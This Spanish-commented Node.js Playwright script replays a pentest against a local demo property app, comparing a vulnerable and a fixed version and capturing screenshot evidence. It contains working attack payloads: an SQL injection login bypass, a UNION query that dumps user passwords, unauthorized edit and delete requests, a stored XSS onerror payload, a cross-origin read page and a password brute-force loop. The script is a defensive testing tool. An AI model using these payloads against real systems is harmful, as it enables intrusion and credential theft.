// Repite los ataques del pentest y guarda capturas reales de cada resultado.
// Uso:  npm run capturas -- v1      (o v2)
// Variables opcionales: BASE_URL, OUT (carpeta de salida), NAVEGADOR
//
// Dos tipos de captura:
//  - interfaz: la aplicación tal como la ve el usuario en el navegador.
//  - petición: se envía la petición HTTP y la respuesta recibida se muestra como texto
//    en una página para poder capturarla. El mismo texto se guarda en un .txt al lado.
// Cada captura comprueba su resultado: si no es el esperado para la versión, el script falla.
const assert = require('node:assert/strict');
const fs = require('node:fs');
const http = require('node:http');
const path = require('node:path');
const { iniciar, pedir, ingresar, abrirNavegador } = require('./arnes');

const version = process.argv[2];
if (!['v1', 'v2'].includes(version)) {
  console.error('Uso: npm run capturas -- v1|v2');
  process.exit(1);
}
const V1 = version === 'v1';
const prefijo = V1 ? 'vulnerabilidad' : 'mitigacion';
const marca = new Date().toISOString().replace(/[-:]/g, '').slice(0, 15);
const salida = path.resolve(process.env.OUT || path.join(__dirname, '..', 'pentest', 'ejecuciones', `${version}-capturas-${marca}`));

const NOMBRES = {
  '01': 'Inyección SQL',
  '02': 'Control de acceso roto',
  '03': 'Exposición de datos sensibles',
  '04': 'XSS almacenado',
  '05': 'Configuración de seguridad incorrecta',
  '06': 'Fallas de autenticación (fuerza bruta)'
};
const CABECERAS = ['access-control-allow-origin', 'content-security-policy', 'x-content-type-options', 'x-frame-options', 'x-powered-by'];
const sinToken = t => t.replace(/eyJ[\w-]+\.[\w-]+\.[\w-]+/g, 'eyJ...[token recortado]');
const indice = [];
let herramienta;

// Índice con los resultados observados en esta ejecución.
function escribirIndice() {
  let md = `# ${V1 ? 'V1 (vulnerable): evidencia de cada vulnerabilidad' : 'V2 (corregida): evidencia de cada mitigación'}

Generado por [\`tests/evidencias-graficas.js\`](../../../../tests/evidencias-graficas.js) el ${new Date().toISOString()}.

- **Versión evaluada:** ${version.toUpperCase()}
- **Herramienta:** ${herramienta}
- **interfaz:** captura directa de la página en el navegador.
- **petición:** petición HTTP real; la respuesta recibida se muestra como texto para poder
  capturarla. El texto completo está en el \`.txt\` del mismo nombre. Los tokens de sesión
  aparecen recortados.

Las cuentas, los correos y las contraseñas son datos de ejemplo.
`;
  for (const vuln of Object.keys(NOMBRES)) {
    md += `\n## ${vuln}. ${NOMBRES[vuln]}\n\n| Captura | Tipo | Qué demuestra | Resultado obtenido |\n|---|---|---|---|\n`;
    const capturas = indice.filter(c => c.vuln === vuln);
    for (const c of capturas) {
      md += `| [\`${path.posix.basename(c.ruta)}\`](./${c.ruta}) | ${c.tipo} | ${c.demuestra} | ${c.resultado.replace(/\|/g, '\\|')} |\n`;
    }
    for (const c of capturas) md += `\n![${c.demuestra}](./${c.ruta})\n`;
  }
  fs.writeFileSync(path.join(salida, 'README.md'), md);
}

(async () => {
  if (fs.existsSync(salida)) throw new Error(`Ya existe ${salida}. No se sobrescriben evidencias.`);
  const servidor = await iniciar();
  const { base } = servidor;
  const { navegador, pagina, alertas } = await abrirNavegador();
  herramienta = `Microsoft Edge ${navegador.version()} con Playwright`;
  if (process.env.NAVEGADOR) herramienta = herramienta.replace('Microsoft Edge', process.env.NAVEGADOR);
  const cierres = [() => navegador.close(), servidor.detener];

  async function guardar(objetivo, vuln, archivo, demuestra, resultado, tipo) {
    const carpeta = `${prefijo}-${vuln}`;
    fs.mkdirSync(path.join(salida, carpeta), { recursive: true });
    await objetivo.screenshot({ path: path.join(salida, carpeta, `${archivo}.png`) });
    indice.push({ vuln, ruta: `${carpeta}/${archivo}.png`, demuestra, resultado, tipo });
    console.log(`${carpeta}/${archivo}.png: ${resultado}`);
  }

  // Envía las peticiones en orden y captura el texto de las respuestas reales.
  async function capturarPeticiones(vuln, archivo, demuestra, peticiones, resumir, servidorUrl = base) {
    const respuestas = [];
    let texto = `${version.toUpperCase()} | ${NOMBRES[vuln]} | ${new Date().toISOString()} | ${servidorUrl}\n`;
    for (const { nota, metodo = 'GET', ruta, quien, token, cuerpo, cabeceras, mostrar = [] } of peticiones) {
      const r = await pedir(servidorUrl, metodo, ruta, { token, cuerpo, cabeceras });
      respuestas.push(r);
      texto += `\n# ${nota}\n> ${metodo} ${ruta}\n`;
      if (token) texto += `> Authorization: Bearer <token de ${quien}>\n`;
      for (const [k, v] of Object.entries(cabeceras || {})) texto += `> ${k}: ${v}\n`;
      if (cuerpo) texto += `> ${JSON.stringify(cuerpo)}\n`;
      texto += `< HTTP ${r.estado}\n`;
      for (const c of mostrar) texto += `< ${c}: ${r.cabeceras.get(c) ?? '(ausente)'}\n`;
      texto += `< ${r.texto}\n`;
    }
    texto = sinToken(texto);
    const resultado = resumir(respuestas);
    const vista = await navegador.newPage({ viewport: { width: 1100, height: 200 } });
    await vista.setContent('<body style="margin:0;background:#fff"><pre style="margin:0;padding:20px;font:14px/1.5 Consolas,monospace;white-space:pre-wrap;overflow-wrap:anywhere;color:#111"></pre>');
    await vista.locator('pre').evaluate((e, t) => { e.textContent = t; }, texto);
    await guardar(vista.locator('pre'), vuln, archivo, demuestra, resultado, 'petición');
    await vista.close();
    fs.writeFileSync(path.join(salida, `${prefijo}-${vuln}`, `${archivo}.txt`), texto);
  }

  async function escribirLogin(email, password) {
    await pagina.goto(`${base}/admin.html`);
    await pagina.fill('#login-email', email);
    await pagina.fill('#login-password', password);
  }
  async function pulsarIngresar() {
    const respuesta = pagina.waitForResponse(r => r.url().endsWith('/api/auth/login'));
    await pagina.getByRole('button', { name: 'Ingresar' }).click();
    const estado = (await respuesta).status();
    await pagina.waitForTimeout(400);
    return estado;
  }
  async function abrirEdificio(posicion) {
    await pagina.goto(base, { waitUntil: 'networkidle' });
    await pagina.locator('.edif-item').nth(posicion).click();
    await pagina.locator('.depa-card').first().waitFor();
    await pagina.waitForTimeout(600);
  }

  try {
    const rosa = await ingresar(base, 'rosa');

    // 01. Inyección SQL
    const inyeccion = "admin@inmoselva.pe' --";
    await escribirLogin(inyeccion, 'loquesea');
    await guardar(pagina, '01', '01-login-payload', 'Correo con SQL inyectado y una contraseña inventada, antes de enviar', 'Payload escrito en el formulario real', 'interfaz');
    const estadoLogin = await pulsarIngresar();
    const entro = await pagina.locator('#panel-agente').isVisible();
    assert.equal(entro, V1);
    await guardar(pagina, '01', '02-login-resultado', 'Resultado de enviar ese formulario', entro ? `HTTP ${estadoLogin}: se abrió el panel sin conocer la contraseña` : `HTTP ${estadoLogin}: "${await pagina.textContent('#login-msg')}"`, 'interfaz');
    const union = "' UNION SELECT id,0,0,0,email,0,0,0,0,password,nombre FROM usuarios--";
    await capturarPeticiones('01', '03-busqueda-union', 'Lectura de la tabla de usuarios desde el buscador público',
      [{ nota: `buscar = ${union}`, ruta: `/api/departamentos?buscar=${encodeURIComponent(union)}` }],
      ([r]) => {
        assert.equal(r.texto.includes('AdminSelva#2024'), V1);
        return V1 ? `HTTP ${r.estado}: devuelve correos y contraseñas de los usuarios` : `HTTP ${r.estado}: ${r.texto}, sin datos`;
      });

    // 02. Control de acceso
    await abrirEdificio(2);
    await guardar(pagina.locator('#panel'), '02', '01-antes', 'Departamento 204, propiedad de Jhon, antes del ataque', await pagina.locator('.depa-card .precio').first().innerText(), 'interfaz');
    const original = (await pedir(base, 'GET', '/api/departamentos/4')).datos;
    await capturarPeticiones('02', '02-editar-ajeno', 'Rosa intenta editar el departamento de Jhon', [
      { nota: 'Rosa edita un departamento que no es suyo', metodo: 'PUT', ruta: '/api/departamentos/4', quien: 'Rosa', token: rosa, cuerpo: { ...original, precio: 1, descripcion: 'PRECIO ALTERADO POR ROSA SIN SER LA DUEÑA' } },
      { nota: 'Estado del departamento después del intento', ruta: '/api/departamentos/4' }
    ], ([r, d]) => {
      assert.equal(r.estado, V1 ? 200 : 403);
      assert.equal(d.datos.precio, V1 ? 1 : original.precio);
      return `HTTP ${r.estado}: el precio ${V1 ? `pasó de ${original.precio} a ${d.datos.precio}` : `sigue en ${d.datos.precio}`}`;
    });
    await abrirEdificio(2);
    await guardar(pagina.locator('#panel'), '02', '03-despues', 'La misma ficha después del ataque, como la ve un visitante', await pagina.locator('.depa-card .precio').first().innerText(), 'interfaz');
    await capturarPeticiones('02', '04-borrar-sin-sesion', 'Borrado de un departamento sin iniciar sesión', [
      { nota: 'DELETE sin cabecera Authorization', metodo: 'DELETE', ruta: '/api/departamentos/3' },
      { nota: 'Consulta posterior del mismo departamento', ruta: '/api/departamentos/3' }
    ], ([r, d]) => {
      assert.deepEqual([r.estado, d.estado], V1 ? [200, 404] : [401, 200]);
      return `HTTP ${r.estado}: el departamento ${V1 ? 'fue borrado' : 'sigue existiendo'}`;
    });

    // 03. Datos sensibles
    await capturarPeticiones('03', '01-perfil-sin-sesion', 'Consulta del perfil del administrador sin iniciar sesión',
      [{ nota: 'Sin cabecera Authorization', ruta: '/api/usuarios/3' }],
      ([r]) => {
        assert.equal(r.estado, V1 ? 200 : 401);
        assert.equal('password' in r.datos, V1);
        return V1 ? `HTTP ${r.estado}: expone la contraseña en texto plano` : `HTTP ${r.estado}: "${r.datos.error}"`;
      });
    if (!V1) {
      await capturarPeticiones('03', '02-perfil-con-sesion', 'Perfil ajeno y perfil propio con la sesión de Rosa', [
        { nota: 'Rosa consulta el perfil del administrador', ruta: '/api/usuarios/3', quien: 'Rosa', token: rosa },
        { nota: 'Rosa consulta su propio perfil', ruta: '/api/usuarios/1', quien: 'Rosa', token: rosa }
      ], ([ajeno, propio]) => {
        assert.deepEqual([ajeno.estado, propio.estado], [403, 200]);
        assert.ok(!('password' in propio.datos));
        return `HTTP ${ajeno.estado} en el ajeno; HTTP ${propio.estado} en el propio, sin contraseña`;
      });
    }

    // 05. Configuración (antes que 04, para que los datos del XSS no aparezcan aquí)
    const atacante = http.createServer((_, res) => {
      res.setHeader('Content-Type', 'text/html; charset=utf-8');
      res.end(`<body style="font:18px sans-serif;padding:24px"><h1>Sitio de otro origen</h1><p>Origen: <b id="o"></b></p>
<p>Intenta leer: ${base}/api/edificios</p><pre id="r" style="white-space:pre-wrap;font-size:14px"></pre><script>
o.textContent = location.origin;
fetch('${base}/api/edificios').then(x => x.text()).then(t => { r.textContent = 'LEÍDO: ' + t; }, e => { r.textContent = 'BLOQUEADO POR EL NAVEGADOR: ' + e; });
</script>`);
    });
    await new Promise(r => atacante.listen(0, '127.0.0.1', r));
    cierres.push(() => new Promise(r => { atacante.closeAllConnections(); atacante.close(r); }));
    const ajena = await navegador.newPage({ viewport: { width: 1000, height: 480 } });
    await ajena.goto(`http://127.0.0.1:${atacante.address().port}`);
    await ajena.waitForFunction(() => document.getElementById('r').textContent);
    const lectura = await ajena.textContent('#r');
    assert.equal(lectura.startsWith('LEÍDO'), V1);
    await guardar(ajena, '05', '01-cors-otro-origen', 'Una página de prueba, servida desde otro origen, intenta leer la API', V1 ? 'El navegador le permite leer la respuesta' : lectura, 'interfaz');
    await ajena.close();
    await capturarPeticiones('05', '02-cabeceras', 'Cabeceras de seguridad y CORS ante un origen desconocido',
      [{ nota: 'Petición con un Origin ajeno', ruta: '/api/edificios', cabeceras: { Origin: 'https://sitio-malicioso.ejemplo' }, mostrar: CABECERAS }],
      ([r]) => {
        assert.equal(r.cabeceras.get('access-control-allow-origin'), V1 ? '*' : null);
        assert.equal(r.cabeceras.has('content-security-policy'), !V1);
        return V1 ? 'Access-Control-Allow-Origin: * y sin cabeceras de seguridad' : 'Sin permiso CORS y con cabeceras de seguridad';
      });
    await capturarPeticiones('05', '03-errores', 'Información que revela un error interno', [
      { nota: 'Alta con datos obligatorios ausentes: provoca un error real de la base', metodo: 'POST', ruta: '/api/departamentos', quien: 'Rosa', token: rosa, cuerpo: { piso: 1 } }
    ], ([r]) => {
      assert.equal(r.estado, 500);
      assert.equal('stack' in r.datos, V1);
      return V1 ? 'HTTP 500: muestra el error de SQLite y las rutas internas' : `HTTP 500: "${r.datos.error}"`;
    });

    // 04. XSS almacenado
    const publicar = (numero, descripcion) => pedir(base, 'POST', '/api/departamentos', {
      token: rosa, cuerpo: { edificio_id: 2, piso: 9, numero, area_m2: 60, habitaciones: 1, banos: 1, precio: 99000, descripcion }
    });
    const payload = `<img src=x onerror="alert('XSS');document.querySelector('h1').textContent='XSS EJECUTADO: página alterada'">`;
    await capturarPeticiones('04', '01-publicacion', 'Publicación de un departamento con HTML y JavaScript en la descripción', [
      { nota: 'Rosa publica el payload', metodo: 'POST', ruta: '/api/departamentos', quien: 'Rosa', token: rosa, cuerpo: { edificio_id: 2, piso: 9, numero: '901', area_m2: 60, habitaciones: 1, banos: 1, precio: 99000, descripcion: payload } }
    ], ([r]) => { assert.equal(r.estado, 201); return `HTTP ${r.estado}: la API guarda el texto tal cual, en ambas versiones`; });
    alertas.length = 0;
    await abrirEdificio(1);
    const titulo = await pagina.locator('#panel h1').innerText();
    assert.equal(titulo.startsWith('XSS EJECUTADO'), V1);
    assert.equal(alertas.length > 0, V1);
    await pagina.locator('.depa-card', { hasText: 'Dpto. 901' }).scrollIntoViewIfNeeded();
    await pagina.locator('#panel').evaluate(e => { e.scrollTop = 0; });
    await guardar(pagina, '04', '02-pagina-del-visitante', 'Lo que ve cualquier visitante al abrir ese edificio', V1 ? `El código se ejecutó: cambió el título y abrió ${alertas.length} alert()` : 'El título no cambió y no se abrió ningún alert()', 'interfaz');
    await guardar(pagina.locator('.depa-card', { hasText: 'Dpto. 901' }), '04', '03-ficha', 'Ficha del departamento con el payload', V1 ? 'El HTML se interpretó: aparece una imagen rota' : 'El HTML se muestra como texto', 'interfaz');

    // 06. Fuerza bruta. Un servidor nuevo deja a cero el contador de la V2.
    const limpio = await iniciar();
    cierres.push(limpio.detener);
    await pagina.goto(`${limpio.base}/admin.html`);
    await pagina.fill('#login-email', 'rosa@inmoselva.pe');
    const codigos = [];
    for (let i = 1; i <= 7; i++) {
      await pagina.fill('#login-password', `intento${i}`);
      codigos.push(await pulsarIngresar());
    }
    assert.deepEqual(codigos, V1 ? Array(7).fill(401) : [401, 401, 401, 401, 401, 429, 429]);
    const aviso = await pagina.textContent('#login-msg');
    await guardar(pagina, '06', '01-septimo-intento', 'Formulario tras 7 contraseñas incorrectas seguidas', `Códigos: ${codigos.join(', ')}. Mensaje: "${aviso}"`, 'interfaz');
    await capturarPeticiones('06', '02-intento-siguiente', 'Intento siguiente, ahora con la contraseña correcta', [
      { nota: 'Octavo intento', metodo: 'POST', ruta: '/api/auth/login', cuerpo: { email: 'rosa@inmoselva.pe', password: 'rosa2024' } }
    ], ([r]) => {
      assert.equal(r.estado, V1 ? 200 : 429);
      return V1 ? 'HTTP 200: un atacante puede seguir probando hasta acertar' : `HTTP 429: "${r.datos.error}"`;
    }, limpio.base);

    escribirIndice();
  } finally {
    for (const cerrar of cierres.reverse()) await cerrar();
  }
})().catch(e => { console.error(e); process.exit(1); });
